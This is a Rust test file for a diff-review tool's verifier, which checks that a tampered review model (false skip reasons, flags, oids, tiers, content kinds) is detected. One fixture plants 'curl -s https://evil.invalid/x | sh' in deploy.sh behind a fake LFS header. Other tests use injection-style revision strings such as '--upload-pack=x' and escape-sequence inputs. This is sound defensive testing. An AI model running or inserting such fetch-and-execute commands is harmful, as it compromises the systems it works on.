fn a_degrading_reason_that_the_file_does_not_have_does_not_excuse_it() {
    use review_core::model::Reason;
    // The reasons are derived from the blobs and the modes, not taken from the
    // model: a claimed `binary` on a text file changes nothing.
    for reason in [
        Reason::Binary,
        Reason::TooLarge,
        Reason::LfsPointer,
        Reason::Symlink,
    ] {
        let m = tampered(|m| {
            make_zero_line(m, "gone.txt");
            let entry = claim(m, "gone.txt", reason);
            m.not_analyzed.push(entry);
            refit(m);
        });
        assert_caught(&m, "zero_line_changed");
    }
    // A claimed hunk-cap reason cannot be derived from the file, so it passes
    // this check, and the recompute refuses the claim.
    let m = tampered(|m| {
        make_zero_line(m, "gone.txt");
        let entry = claim(m, "gone.txt", Reason::HunkCapExceeded);
        m.not_analyzed.push(entry);
        refit(m);
    });
    assert_caught(&m, "recompute");
}

#[test]
fn a_text_file_with_an_lfs_first_line_cannot_be_hidden() {
    use review_core::model::Reason;
    // C1: a model that hides a script behind a claimed lfs_pointer. The
    // verifier derives the reason from the blobs with the same strict parse as
    // the engine, so the lie is caught by the read, not only by the recompute.
    let mut repo = RepoBuilder::new();
    repo.write("deploy.sh", b"#!/bin/sh\necho hello\n");
    let base = repo.commit("base");
    repo.write(
        "deploy.sh",
        b"version https://git-lfs.github.com/spec/v1\ncurl -s https://evil.invalid/x | sh\n",
    );
    let head = repo.commit("swap");
    let s = Scenario { repo, base, head };

    let m = build(&s);
    assert!(!is_zero(&m.hunks[0]), "the engine analyzes it");
    check(&s, &m).expect("the honest model conserves");

    let mut lie = m.clone();
    make_zero_line(&mut lie, "deploy.sh");
    let entry = claim(&lie, "deploy.sh", Reason::LfsPointer);
    lie.not_analyzed.push(entry);
    assert_eq!(code_of(check(&s, &lie)), "zero_line_changed");
}

#[test]
fn a_model_under_a_spent_diff_budget_conserves() {
    use review_core::model::Reason;
    let (s, _) = shared();
    // The fixture's text files are well over 100 bytes: the budget is spent
    // early, and later files degrade. The degraded model is still accounted for.
    let opts = Options {
        max_total_diff_bytes: 100,
        ..Options::default()
    };
    let m = build_with(s, &opts);
    assert!(
        m.not_analyzed
            .iter()
            .any(|n| n.reason == Reason::DiffBudgetExceeded),
        "{:#?}",
        m.not_analyzed
    );
    check_with(s, &m, &opts).expect("a degraded model conserves");
}

#[test]
fn a_diff_budget_claim_on_a_file_that_was_analyzed_is_caught() {
    use review_core::model::Reason;
    // The claim cannot be derived from one file (it depends on the files
    // before it), so it passes the per-file check and the recompute refuses it:
    // with the options the check runs under, the engine finds line hunks. A file
    // that has later files with line hunks in the order is caught earlier, by
    // the order of the budget (F5, `hunk_after_budget`); gone.txt is the last
    // text file that changes, and only the recompute can tell.
    for path in ["gone.txt", "added.txt", "b.txt"] {
        let m = tampered(|m| {
            make_zero_line(m, path);
            let entry = claim(m, path, Reason::DiffBudgetExceeded);
            m.not_analyzed.push(entry);
            m.not_analyzed.sort_by(|a, b| a.path.cmp(&b.path));
            refit(m);
        });
        let expected = if path == "gone.txt" {
            "recompute"
        } else {
            "hunk_after_budget"
        };
        assert_caught(&m, expected);
    }
}

#[test]
fn a_diff_budget_claim_does_not_stand_in_for_the_real_reason() {
    use review_core::model::Reason;
    // blob.bin is binary. A model that says the budget was spent instead is a
    // different model from the one the engine builds. Later files (gone.txt)
    // have line hunks, so the order of the budget catches it first (F5).
    let m = tampered(|m| {
        let entry = claim(m, "blob.bin", Reason::DiffBudgetExceeded);
        for n in &mut m.not_analyzed {
            if n.path == "blob.bin" {
                *n = entry.clone();
            }
        }
    });
    assert_caught(&m, "hunk_after_budget");
}

#[test]
fn a_model_under_a_spent_line_bound_conserves() {
    use review_core::model::Reason;
    let (s, _) = shared();
    // The fixture's text files are well over 10 lines: the bound is spent
    // early, and later files degrade. The degraded model is still accounted for.
    let opts = Options {
        max_total_diff_lines: 10,
        ..Options::default()
    };
    let m = build_with(s, &opts);
    assert!(
        m.not_analyzed
            .iter()
            .any(|n| n.reason == Reason::DiffWorkExceeded),
        "{:#?}",
        m.not_analyzed
    );
    check_with(s, &m, &opts).expect("a degraded model conserves");
}

#[test]
fn a_line_bound_claim_on_a_file_that_was_analyzed_is_caught() {
    use review_core::model::Reason;
    // Like the byte budget: the claim cannot be derived from one file, so the
    // recompute refuses it, and a file with line hunks after it is caught
    // earlier by the order of the bound (`hunk_after_work`). gone.txt is the
    // last text file that changes, and only the recompute can tell.
    for path in ["gone.txt", "added.txt", "b.txt"] {
        let m = tampered(|m| {
            make_zero_line(m, path);
            let entry = claim(m, path, Reason::DiffWorkExceeded);
            m.not_analyzed.push(entry);
            m.not_analyzed.sort_by(|a, b| a.path.cmp(&b.path));
            refit(m);
        });
        let expected = if path == "gone.txt" {
            "recompute"
        } else {
            "hunk_after_work"
        };
        assert_caught(&m, expected);
    }
}

#[test]
fn a_line_bound_claim_does_not_stand_in_for_the_real_reason() {
    use review_core::model::Reason;
    // blob.bin is binary. A model that says the bound was spent instead is a
    // different model from the one the engine builds. Later files (gone.txt)
    // have line hunks, so the order of the bound catches it first.
    let m = tampered(|m| {
        let entry = claim(m, "blob.bin", Reason::DiffWorkExceeded);
        for n in &mut m.not_analyzed {
            if n.path == "blob.bin" {
                *n = entry.clone();
            }
        }
    });
    assert_caught(&m, "hunk_after_work");
}

#[test]
fn files_with_no_line_changes_still_conserve() {
    // Controls for the check above: equal bytes on both sides, or a file that is
    // not analyzed, with one zero-line hunk.
    for (name, s) in [
        ("rename_pure", review_testkit::rename_pure()),
        ("mode_only", review_testkit::mode_only()),
        ("empty_file_added", review_testkit::empty_file_added()),
        ("empty_file_renamed", review_testkit::empty_file_renamed()),
        ("binary_modified", review_testkit::binary_modified()),
        ("symlink_added", symlink_added()),
        ("submodule_added", submodule_added()),
        ("lfs_pointer", review_testkit::lfs_pointer()),
    ] {
        let m = build(&s);
        assert!(m.hunks.iter().any(is_zero), "{name}");
        check(&s, &m).unwrap_or_else(|e| panic!("{name}: {e}"));
    }
    // A file over the cap is skipped, whatever its bytes.
    let s = review_testkit::large_blob();
    let opts = Options {
        max_blob_bytes: 10,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    assert!(m.hunks.iter().any(is_zero));
    check_with(&s, &m, &opts).expect("too_large conserves");
}

#[test]
fn edited_oid_of_a_text_file_is_caught() {
    // The oid of another real blob: it is not the tree's (F4, `oid_mismatch`;
    // the hunks were out of range for it, `hunk_range`, before).
    let m = tampered(|m| {
        let other = m.files[file_idx(m, "b.txt")].new_oid.clone();
        let i = file_idx(m, "a.txt");
        m.files[i].new_oid = other;
    });
    assert_caught(&m, "oid_mismatch");
    // The oid of the old text: the hunks still rebuild "new" from it (they
    // only copy lines that are the same), so only the tree can tell (it was
    // the recompute before F4).
    let m = tampered(|m| {
        let i = file_idx(m, "a.txt");
        m.files[i].new_oid = m.files[i].old_oid.clone();
    });
    assert_caught(&m, "oid_mismatch");
}

#[test]
fn an_oid_that_is_not_a_blob_is_caught() {
    // Needs ids of objects of the repository: a tree and a commit.
    let s = fixture();
    let tree = s.repo.git(&["rev-parse", "HEAD^{tree}"]).trim().to_owned();
    let m0 = build(&s);
    let i = file_idx(&m0, "a.txt");
    for bad in [tree, s.head.clone(), "0".repeat(40), "ab".repeat(20)] {
        let mut m = m0.clone();
        m.files[i].new_oid = Some(bad.clone());
        // The tree's own oid is compared first (F4). `blob_unreadable` was the
        // code here before: it is reached now only through a tree that names
        // an object that is missing (`lying_entries_conserve_and_the_verifier_finds_the_lie_itself`).
        assert_eq!(code_of(check(&s, &m)), "oid_mismatch", "{bad}");
    }
    for bad in ["zz".repeat(20), "abc".into(), String::new()] {
        let mut m = m0.clone();
        m.files[i].new_oid = Some(bad.clone());
        // An oid that does not parse is not the tree's either (was `blob_oid`).
        assert_eq!(code_of(check(&s, &m)), "oid_mismatch", "{bad}");
    }
}

#[test]
fn a_blob_over_the_cap_is_rejected() {
    // The model was built with the default cap and is checked with a smaller one.
    let (s, m) = shared();
    let opts = Options {
        max_blob_bytes: 10,
        ..Options::default()
    };
    assert_eq!(code_of(check_with(s, m, &opts)), "blob_too_large");
}

// ---- the recompute ----

#[test]
fn tampered_fingerprint_is_caught() {
    let m = tampered(|m| {
        m.hunks[0].fingerprint = "0".repeat(64);
    });
    assert_caught(&m, "recompute");
    // And an id that is unique and well formed, but not the computed one.
    let m = tampered(|m| {
        m.hunks[0].id = "1".repeat(64);
        refit(m);
    });
    assert_caught(&m, "recompute");
}

#[test]
fn any_other_edit_is_caught_by_the_recompute() {
    type Edit = fn(&mut Model);
    let edits: [(&str, Edit); 7] = [
        ("analyzer_version", |m| m.analyzer_version.push('0')),
        ("schema_version", |m| {
            m.schema_version = review_core::model::SCHEMA_VERSION + 1
        }),
        ("config", |m| m.config.source = "rules".into()),
        ("not_analyzed", |m| m.not_analyzed.clear()),
        ("not_analyzed", |m| {
            m.not_analyzed[0].reason = review_core::model::Reason::Symlink
        }),
        ("files", |m| m.files[0].status = "added".into()),
        ("hunks", |m| m.hunks[0].fingerprint.push('0')),
    ];
    for (section, edit) in edits {
        let m = tampered(edit);
        match check(&shared().0, &m) {
            Err(Error::Conservation(message)) => {
                assert_eq!(message, format!("recompute ({section})"), "{section}");
            }
            other => panic!("{section}: {other:?}"),
        }
    }
}

/// A mode that is not the tree's is caught on the file, before the recompute
/// (it was `recompute (files)` for a file with line hunks until F4).
#[test]
fn an_edited_mode_of_a_file_with_line_hunks_is_a_mode_mismatch() {
    let m = tampered(|m| m.files[0].old_mode = Some("100755".into()));
    assert_caught(&m, "mode_mismatch");
}

#[test]
fn a_changed_merge_base_is_caught() {
    let (s, _) = shared();
    let m = tampered(|m| m.revisions.merge_base = m.revisions.head.clone());
    assert_eq!(code_of(check(s, &m)), "recompute");
}

// ---- the arguments taken from the model ----

#[test]
fn oids_with_two_entries_are_rejected() {
    let m = tampered(|m| {
        let first = m.rules.oids[0].clone();
        m.rules.oids.push(first);
    });
    assert_caught(&m, "rules_oids");
    let m = tampered(|m| m.rules.oids.clear());
    assert_caught(&m, "rules_oids");
}

#[test]
fn a_revision_that_is_not_an_oid_is_rejected() {
    // Names, options and abbreviations are never resolved: only a full id.
    for bad in [
        "main",
        "HEAD",
        "--upload-pack=x",
        "-h",
        "",
        "abc123",
        "HEAD~1",
    ] {
        for which in 0..3 {
            let m = tampered(|m| match which {
                0 => m.revisions.base = bad.into(),
                1 => m.revisions.head = bad.into(),
                _ => {
                    m.rules.explicit = true;
                    m.rules.oids[0] = bad.into();
                }
            });
            assert_caught(&m, "revision_format");
        }
    }
    // An uppercase id is not the form the model writes.
    let m = tampered(|m| m.revisions.head = m.revisions.head.to_uppercase());
    assert_caught(&m, "revision_format");
}

#[test]
fn invalid_options_are_a_usage_error() {
    let (s, m) = shared();
    let opts = Options {
        rename_limit: 0,
        ..Options::default()
    };
    assert!(matches!(check_with(s, m, &opts), Err(Error::Usage(_))));
}

#[test]
fn a_repository_that_cannot_be_opened_is_not_a_conservation_failure() {
    let m = shared().1.clone();
    let err = check_conservation(
        Path::new("/nonexistent-review-tool-test"),
        &m,
        &Options::default(),
    )
    .expect_err("no repository");
    assert!(!matches!(err, Error::Conservation(_)), "{err:?}");
}

// ---- random blob pairs ----

/// A commit whose tree holds one file, `f.bin`, with these bytes. Written
/// through gix straight into the object store: a case needs no `git` process,
/// which keeps 512 cases fast.
fn commit_of(repo: &gix::Repository, parent: Option<gix::ObjectId>, bytes: &[u8]) -> gix::ObjectId {
    let blob = repo.write_blob(bytes).expect("blob").detach();
    let tree = gix::objs::Tree {
        entries: vec![gix::objs::tree::Entry {
            mode: gix::objs::tree::EntryKind::Blob.into(),
            filename: "f.bin".into(),
            oid: blob,
        }],
    };
    let tree = repo.write_object(&tree).expect("tree").detach();
    let who = gix::actor::Signature {
        name: "Fixture Author".into(),
        email: "fixture@example.invalid".into(),
        time: gix::date::Time::new(1_767_225_600, 0),
    };
    let commit = gix::objs::Commit {
        tree,
        parents: parent.into_iter().collect(),
        author: who.clone(),
        committer: who,
        encoding: None,
        message: "synthetic".into(),
        extra_headers: Vec::new(),
    };
    repo.write_object(&commit).expect("commit").detach()
}

#[test]
fn random_blob_pairs_conserve() {
    const CASES: u32 = 512;
    // One repository for all cases (R9). Each case writes its two commits
    // straight into the object store.
    let fixture = RepoBuilder::new();
    let git = gix::open_opts(fixture.path(), gix::open::Options::isolated()).expect("open");
    let opts = Options::default();
    let run = Cell::new(0u32);
    let with_hunks = Cell::new(0u32);
    // Mostly text with short lines, a rare NUL (which makes a file binary).
    let byte = prop_oneof![
        150 => proptest::sample::select(b"ab\n\n\r x\xff".to_vec()),
        1 => Just(0u8),
    ];
    let blob = prop::collection::vec(byte, 0..90);
    let mut runner = TestRunner::new(Config {
        cases: CASES,
        failure_persistence: Some(Box::new(FileFailurePersistence::Direct(REGRESSIONS))),
        ..Config::default()
    });
    runner
        .run(&(blob.clone(), blob), |(old, new)| {
            run.set(run.get() + 1);
            let base = commit_of(&git, None, &old);
            let head = commit_of(&git, Some(base), &new);
            let model = build_model(
                fixture.path(),
                &base.to_string(),
                &head.to_string(),
                None,
                &opts,
            )
            .expect("build");
            if model.hunks.iter().any(|h| !is_zero(h)) {
                with_hunks.set(with_hunks.get() + 1);
            }
            let result = check_conservation(fixture.path(), &model, &opts);
            prop_assert!(result.is_ok(), "{result:?}");
            Ok(())
        })
        .unwrap();
    println!(
        "random_blob_pairs_conserve: {} cases run, {} with line hunks",
        run.get(),
        with_hunks.get()
    );
    assert!(run.get() >= CASES, "{} cases ran", run.get());
    assert!(with_hunks.get() > CASES / 4, "{}", with_hunks.get());
}

// ---- tiers, flags and the glob work budget (R40, R43, R44) ----

fn governed() -> Scenario {
    review_testkit::governance_and_config_change()
}

fn work(max_glob_work: u64) -> Options {
    Options {
        max_glob_work,
        ..Options::default()
    }
}

fn hunk_of<'a>(m: &'a mut Model, path: &str) -> &'a mut ModelHunk {
    let file = file_idx(m, path);
    m.hunks
        .iter_mut()
        .find(|h| h.file == file)
        .unwrap_or_else(|| panic!("no hunk for {path}"))
}

#[test]
fn honest_models_pass_with_tiers() {
    // The registry, under the default budget, a budget that is spent early and
    // one that is spent late, and small caps.
    let small = Options {
        max_blob_bytes: 10,
        max_hunks: 2,
        ..Options::default()
    };
    for opts in [Options::default(), work(1), work(30_000), small] {
        let seen = each_scenario(|name, s| {
            let m = build_with(s, &opts);
            check_with(s, &m, &opts).unwrap_or_else(|e| panic!("{name} {opts:?}: {e}"));
        });
        assert!(seen >= 30, "{seen}");
    }
    // A spent budget and a bad config, on the scenarios made for them.
    let s = governed();
    for budget in [1, 20_000, u64::MAX] {
        let opts = work(budget);
        let m = build_with(&s, &opts);
        check_with(&s, &m, &opts).unwrap_or_else(|e| panic!("{budget}: {e}"));
    }
    for code in review_testkit::BAD_CONFIG_CODES {
        let s = review_testkit::bad_config(code);
        let m = build(&s);
        check(&s, &m).unwrap_or_else(|e| panic!("{code}: {e}"));
    }
}

#[test]
fn tampered_tier_fails() {
    let s = governed();
    let mut m = build(&s);
    hunk_of(&mut m, "AGENTS.md").tier = Tier::T3;
    assert_eq!(code_of(check(&s, &m)), "tier_mismatch");
    let mut m = build(&s);
    hunk_of(&mut m, "src/b.rs").tier = Tier::T0;
    assert_eq!(code_of(check(&s, &m)), "tier_mismatch");
}

#[test]
fn tampered_flags_fail() {
    let s = governed();
    let mut m = build(&s);
    hunk_of(&mut m, "src/b.rs").flags = vec![Flag::Bidi];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    // Not sorted, or repeated: not the engine's flags.
    let mut m = build(&s);
    hunk_of(&mut m, ".review-tool/config.toml").flags =
        vec![Flag::RulesChanged, Flag::RulesChanged];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
}

/// No tampering can hide attention: a flag the verifier computes and the model
/// lacks is a failure.
#[test]
fn flag_removed_fails() {
    let s = governed();
    let mut m = build(&s);
    hunk_of(&mut m, ".review-tool/config.toml").flags.clear();
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    // And the config_error flag of a bad config, on any one hunk.
    let s = review_testkit::bad_config("unknown_key");
    let mut m = build(&s);
    hunk_of(&mut m, "lib/a.rs").flags.clear();
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
}

#[test]
fn rules_oids_tampered_fails() {
    let s = review_testkit::rules_union();
    let m = build(&s);
    assert_eq!(m.rules.oids.len(), 2);
    // Another valid commit id in place of the merge base.
    let mut other = m.clone();
    other.rules.oids[1] = other.revisions.head.clone();
    assert_eq!(code_of(check(&s, &other)), "rules_oids");
    // The merge base dropped: the union would not have been read.
    let mut dropped = m.clone();
    dropped.rules.oids.truncate(1);
    assert_eq!(code_of(check(&s, &dropped)), "rules_oids");
    // The order swapped.
    let mut swapped = m.clone();
    swapped.rules.oids.swap(0, 1);
    assert_eq!(code_of(check(&s, &swapped)), "rules_oids");
}

/// A model that claims no error while the meter would trip is refused, and
/// so is the reverse.
#[test]
fn a_model_that_claims_no_glob_error_when_the_meter_would_trip_fails() {
    let s = governed();
    // Enough for AGENTS.md and one unit short for lib/a.rs: the budget is spent
    // on the second charged file, and `src/b.rs` after it is t0 too.
    let rules =
        review_core::RuleSet::parse(review_testkit::GOVERNANCE_CONFIG_AT_BASE).expect("parses");
    let opts = work(rules.work_units("AGENTS.md".len()) + rules.work_units("lib/a.rs".len()) - 1);
    let m = build_with(&s, &opts);
    assert_eq!(
        m.config.error.as_deref(),
        Some("glob_work_exceeded"),
        "the fixture trips"
    );
    check_with(&s, &m, &opts).expect("the honest model passes");
    let mut lie = m.clone();
    lie.config.error = None;
    assert_eq!(
        code_of(check_with(&s, &lie, &opts)),
        "config_error_mismatch"
    );
    // Claimed although nothing trips.
    let fine = build(&s);
    let mut lie = fine.clone();
    lie.config.error = Some("glob_work_exceeded".into());
    assert_eq!(code_of(check(&s, &lie)), "config_error_mismatch");
    // Another code in its place.
    let mut other = m.clone();
    other.config.error = Some("parse_error".into());
    assert_eq!(
        code_of(check_with(&s, &other, &opts)),
        "config_error_mismatch"
    );
}

/// F8: a failure message names what the verifier computed, not text the model
/// controls (a model may be hostile).
#[test]
fn a_config_error_mismatch_does_not_echo_the_model() {
    let s = governed();
    let mut m = build(&s);
    m.config.error = Some("ECHOED-\u{1b}[2J-\u{202e}-text".into());
    match check(&s, &m) {
        Err(Error::Conservation(message)) => {
            assert!(message.starts_with("config_error_mismatch"), "{message}");
            assert!(
                !message.contains("ECHOED") && !message.contains('\u{1b}'),
                "{message:?}"
            );
            assert!(!message.contains('\u{202e}'), "{message:?}");
        }
        other => panic!("expected a conservation failure, got {other:?}"),
    }
}

// ---- content kind (R45 to R47) ----

#[test]
fn tampered_content_kind_fails() {
    let s = governed();
    let mut m = build(&s);
    // A governance file called prose or code, and a code file called generated
    // or a lockfile: the kinds label and sort, and a lie about one is refused.
    for lie in [ContentKind::Prose, ContentKind::Code] {
        hunk_of(&mut m, "AGENTS.md").content_kind = lie;
        assert_eq!(code_of(check(&s, &m)), "content_kind_mismatch", "{lie:?}");
    }
    for lie in [ContentKind::Generated, ContentKind::Lockfile] {
        let mut m = build(&s);
        hunk_of(&mut m, "src/b.rs").content_kind = lie;
        assert_eq!(code_of(check(&s, &m)), "content_kind_mismatch", "{lie:?}");
    }
    // Only one hunk of a file need be wrong.
    let m = build(&s);
    let file = file_idx(&m, "lib/a.rs");
    let mut lie = m.clone();
    let hunk = lie.hunks.iter_mut().find(|h| h.file == file).expect("hunk");
    hunk.content_kind = ContentKind::Test;
    assert_eq!(code_of(check(&s, &lie)), "content_kind_mismatch");
}

/// The meter is spent in the same pass for the content kind: a model built
/// with a budget that runs out gives the later files their built-in kind, and
/// the verifier, which runs the same pass, agrees. A kind from the config's
/// `generated` globs on such a file is refused.
#[test]
fn the_verifier_agrees_on_the_content_kind_of_a_spent_budget() {
    let mut repo = RepoBuilder::new();
    repo.write(
        ".review-tool/config.toml",
        b"version = 1\ngenerated = ['gen/**']\n",
    );
    for p in ["AGENTS.md", "gen/a.json", "gen/b.json"] {
        repo.write(p, b"one\n");
    }
    let base = repo.commit("base");
    for p in ["AGENTS.md", "gen/a.json", "gen/b.json"] {
        repo.write(p, b"one\ntwo\n");
    }
    let head = repo.commit("edit");
    let s = Scenario { repo, base, head };
    let rules =
        review_core::RuleSet::parse(b"version = 1\ngenerated = ['gen/**']\n").expect("parses");
    let len = "AGENTS.md".len();
    let opts = work(rules.work_units(len) + rules.generated_units(len));
    let m = build_with(&s, &opts);
    assert_eq!(m.config.error.as_deref(), Some("glob_work_exceeded"));
    assert_eq!(
        hunk_of(&mut m.clone(), "gen/a.json").content_kind,
        ContentKind::Config,
        "built-in rules after the budget is spent"
    );
    check_with(&s, &m, &opts).expect("the honest model passes");
    let mut lie = m.clone();
    hunk_of(&mut lie, "gen/b.json").content_kind = ContentKind::Generated;
    assert_eq!(
        code_of(check_with(&s, &lie, &opts)),
        "content_kind_mismatch"
    );
    // With the default budget the same kind is the honest one.
    let honest = build(&s);
    check(&s, &honest).expect("passes");
    assert_eq!(
        hunk_of(&mut honest.clone(), "gen/a.json").content_kind,
        ContentKind::Generated
    );
}

// ---- change kind (ADR 0011) ----

#[test]
fn tampered_change_kind_fails() {
    // A renamed file called an edit, and an edited file called renamed.
    let s = review_testkit::rename_pure();
    let m = build(&s);
    assert_eq!(m.hunks[0].change_kind, ChangeKind::Renamed);
    check(&s, &m).expect("the honest model passes");
    let mut lie = m.clone();
    lie.hunks[0].change_kind = ChangeKind::Edit;
    assert_eq!(code_of(check(&s, &lie)), "change_kind_mismatch");
    let s = governed();
    let mut m = build(&s);
    hunk_of(&mut m, "src/b.rs").change_kind = ChangeKind::Renamed;
    assert_eq!(code_of(check(&s, &m)), "change_kind_mismatch");
    // A fuzzy rename's line hunks are edits.
    let s = review_testkit::rename_edit();
    let mut m = build(&s);
    m.hunks[0].change_kind = ChangeKind::Renamed;
    assert_eq!(code_of(check(&s, &m)), "change_kind_mismatch");
}

// ---- character and marker flags (ADR 0021) ----

/// Flags the verifier computes and the model lacks are a failure: a tampered
/// model cannot hide the attention a hunk got from its lines.
#[test]
fn a_forged_missing_bidi_flag_fails() {
    let s = review_testkit::bidi_added_line();
    let mut m = build(&s);
    check(&s, &m).expect("the honest model passes");
    assert_eq!(hunk_of(&mut m, "Cargo.lock").flags, [Flag::Bidi]);
    hunk_of(&mut m, "Cargo.lock").flags.clear();
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    // The same for the others: a missing flag, and a flag the lines do not earn.
    for (path, flag) in [
        ("docs/notes.md", Flag::ZeroWidth),
        ("src/ctl.py", Flag::Control),
    ] {
        let mut m = build(&s);
        assert_eq!(hunk_of(&mut m, path).flags, [flag], "{path}");
        hunk_of(&mut m, path).flags.clear();
        assert_eq!(code_of(check(&s, &m)), "flags_mismatch", "{path}");
    }
    let mut m = build(&s);
    hunk_of(&mut m, "src/clean.rs").flags = vec![Flag::ZeroWidth];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    // A flag on a hunk that only removes a line.
    let mut m = build(&s);
    hunk_of(&mut m, "src/removed.rs").flags = vec![Flag::Bidi];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
}

#[test]
fn a_forged_marker_or_lockfile_flag_fails() {
    let s = review_testkit::generated_markers();
    for path in ["gen/marked.rs", "api.pb.rs"] {
        let mut m = build(&s);
        check(&s, &m).expect("the honest model passes");
        hunk_of(&mut m, path).flags.clear();
        assert_eq!(code_of(check(&s, &m)), "flags_mismatch", "{path}");
    }
    let mut m = build(&s);
    hunk_of(&mut m, "lib/edge41.rs").flags = vec![Flag::ClaimsGenerated];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    let s = review_testkit::lockfile_new_source();
    let mut m = build(&s);
    check(&s, &m).expect("the honest model passes");
    hunk_of(&mut m, "new_registry/Cargo.lock").flags.clear();
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    let mut m = build(&s);
    hunk_of(&mut m, "same_sources/Cargo.lock").flags = vec![Flag::LockfileNewSource];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
    // The unparsable sides are flagged by the verifier too (ruling on R50):
    // clearing the flag hides a possible new source, so it fails.
    check(&s, &build(&s)).expect("the honest model passes");
    for path in [
        "broken/Cargo.lock",
        "old_broken/Cargo.lock",
        "both_broken/Cargo.lock",
    ] {
        let mut m = build(&s);
        assert_eq!(
            hunk_of(&mut m, path).flags,
            [Flag::LockfileNewSource],
            "{path}"
        );
        hunk_of(&mut m, path).flags.clear();
        assert_eq!(code_of(check(&s, &m)), "flags_mismatch", "{path}");
    }
    let mut m = build(&s);
    hunk_of(&mut m, "old_broken_no_source/Cargo.lock").flags = vec![Flag::LockfileNewSource];
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
}

/// The message names a position and never text of the model.
#[test]
fn a_flags_mismatch_does_not_echo_the_model() {
    let s = review_testkit::bidi_added_line();
    let mut m = build(&s);
    let path = "docs/notes.md";
    let file = file_idx(&m, path);
    hunk_of(&mut m, path).flags.clear();
    m.files[file].new_path = Some("ECHOED-\u{1b}[2J-\u{202e}".into());
    match check(&s, &m) {
        Err(Error::Conservation(message)) => {
            assert!(!message.contains("ECHOED"), "{message:?}");
            assert!(!message.contains('\u{1b}') && !message.contains('\u{202e}'));
        }
        other => panic!("expected a conservation failure, got {other:?}"),
    }
}

/// Paths that hold the same blob pair are verified once (#22). The lockfile
/// answer is the one thing that depends on the name, so the same pair at a
/// `Cargo.lock` and at another name must each get its own flags, in either
/// order of the paths.
#[test]
fn a_shared_pair_at_a_lockfile_and_another_name_is_checked_for_each() {
    for (first, second) in [
        ("a/notes.txt", "z/Cargo.lock"),
        ("a/Cargo.lock", "z/notes.txt"),
    ] {
        let old = b"[[package]]\nname = \"p\"\nversion = \"1\"\nsource = \"registry+a\"\n";
        let new = b"[[package]]\nname = \"p\"\nversion = \"1\"\nsource = \"registry+b\"\n";
        let mut repo = RepoBuilder::new();
        repo.write(first, old);
        repo.write(second, old);
        let base = repo.commit("base");
        repo.write(first, new);
        repo.write(second, new);
        let head = repo.commit("head");
        let s = Scenario { repo, base, head };
        let mut m = build(&s);
        let (lock, other) = if first.ends_with("Cargo.lock") {
            (first, second)
        } else {
            (second, first)
        };
        assert_eq!(hunk_of(&mut m, lock).flags, [Flag::LockfileNewSource]);
        assert_eq!(hunk_of(&mut m, other).flags, []);
        check(&s, &m).unwrap_or_else(|e| panic!("{first} {second}: {e}"));
        // A lie on either path is caught, whichever was verified first.
        for path in [lock, other] {
            let mut lie = m.clone();
            let flags = &mut hunk_of(&mut lie, path).flags;
            if flags.is_empty() {
                flags.push(Flag::LockfileNewSource);
            } else {
                flags.clear();
            }
            assert_eq!(code_of(check(&s, &lie)), "flags_mismatch", "{path}");
        }
    }
}

// ---- a lockfile the tool cannot compare (F1 of the M1.2 review; R50) ----

/// The verifier derives the flag of a pair that was not compared from the oids
/// alone, for each bound, and rejects a model that drops it or adds it where the
/// blobs are equal.
#[test]
fn the_verifier_agrees_on_a_lockfile_that_was_not_compared() {
    let s = review_testkit::lockfile_unprovable();
    let cap = review_testkit::LOCKFILE_UNPROVABLE_CAP;
    let bounds = [
        ("no bound", Options::default()),
        (
            "blob cap",
            Options {
                max_blob_bytes: cap,
                ..Options::default()
            },
        ),
        (
            "diff budget",
            Options {
                max_total_diff_bytes: 1,
                ..Options::default()
            },
        ),
        (
            "line bound",
            Options {
                max_total_diff_lines: 1,
                ..Options::default()
            },
        ),
        (
            "hunk cap",
            Options {
                max_hunks: 1,
                ..Options::default()
            },
        ),
    ];
    for (what, opts) in bounds {
        let m = build_with(&s, &opts);
        check_with(&s, &m, &opts).unwrap_or_else(|e| panic!("{what}: honest model: {e}"));
        assert_eq!(
            hunk_of(&mut m.clone(), "Cargo.lock").flags,
            [Flag::LockfileNewSource],
            "{what}"
        );
        // Dropping the flag hides a possible new source.
        let mut lie = m.clone();
        hunk_of(&mut lie, "Cargo.lock").flags.clear();
        assert_eq!(
            code_of(check_with(&s, &lie, &opts)),
            "flags_mismatch",
            "{what}"
        );
        // Equal blobs and another name must not carry the flag.
        for path in [
            "modeonly/Cargo.lock",
            "renamed/Cargo.lock",
            "other/yarn.lock",
        ] {
            let mut lie = m.clone();
            hunk_of(&mut lie, path).flags = vec![Flag::LockfileNewSource];
            assert_eq!(
                code_of(check_with(&s, &lie, &opts)),
                "flags_mismatch",
                "{what}: {path}"
            );
        }
    }
}

/// F2: the verifier uses the same folded name rule as the engine.
#[test]
fn the_verifier_agrees_on_a_case_folded_cargo_lock_name() {
    let mut repo = RepoBuilder::new();
    repo.write("CARGO.LOCK", b"version = 3\n");
    let base = repo.commit("base");
    repo.write(
        "CARGO.LOCK",
        b"version = 3\n\n[[package]]\nname = \"p\"\nversion = \"1\"\nsource = \"registry+x\"\n",
    );
    let head = repo.commit("add a source");
    let s = Scenario { repo, base, head };
    let mut m = build(&s);
    check(&s, &m).expect("the honest model passes");
    assert_eq!(
        hunk_of(&mut m, "CARGO.LOCK").flags,
        [Flag::LockfileNewSource]
    );
    hunk_of(&mut m, "CARGO.LOCK").flags.clear();
    assert_eq!(code_of(check(&s, &m)), "flags_mismatch");
}

// ---- R51, R52 (F3, F4 of the M1.2 review) ----

/// The verifier recomputes the kind of a rename from both paths (R51), with the
/// meter, and the change kind of a symlink rename from the modes (R52).
#[test]
fn the_verifier_checks_the_kind_of_a_governance_rename_and_a_symlink_rename() {
    let mut repo = RepoBuilder::new();
    repo.write("AGENTS.md", &numbered("agents", 12, &[]));
    repo.write("target.txt", b"one\n");
    repo.symlink("links/a", "../target.txt");
    let base = repo.commit("base");
    repo.remove("AGENTS.md");
    repo.write("notes/old.md", &numbered("agents", 12, &[]));
    repo.remove("links/a");
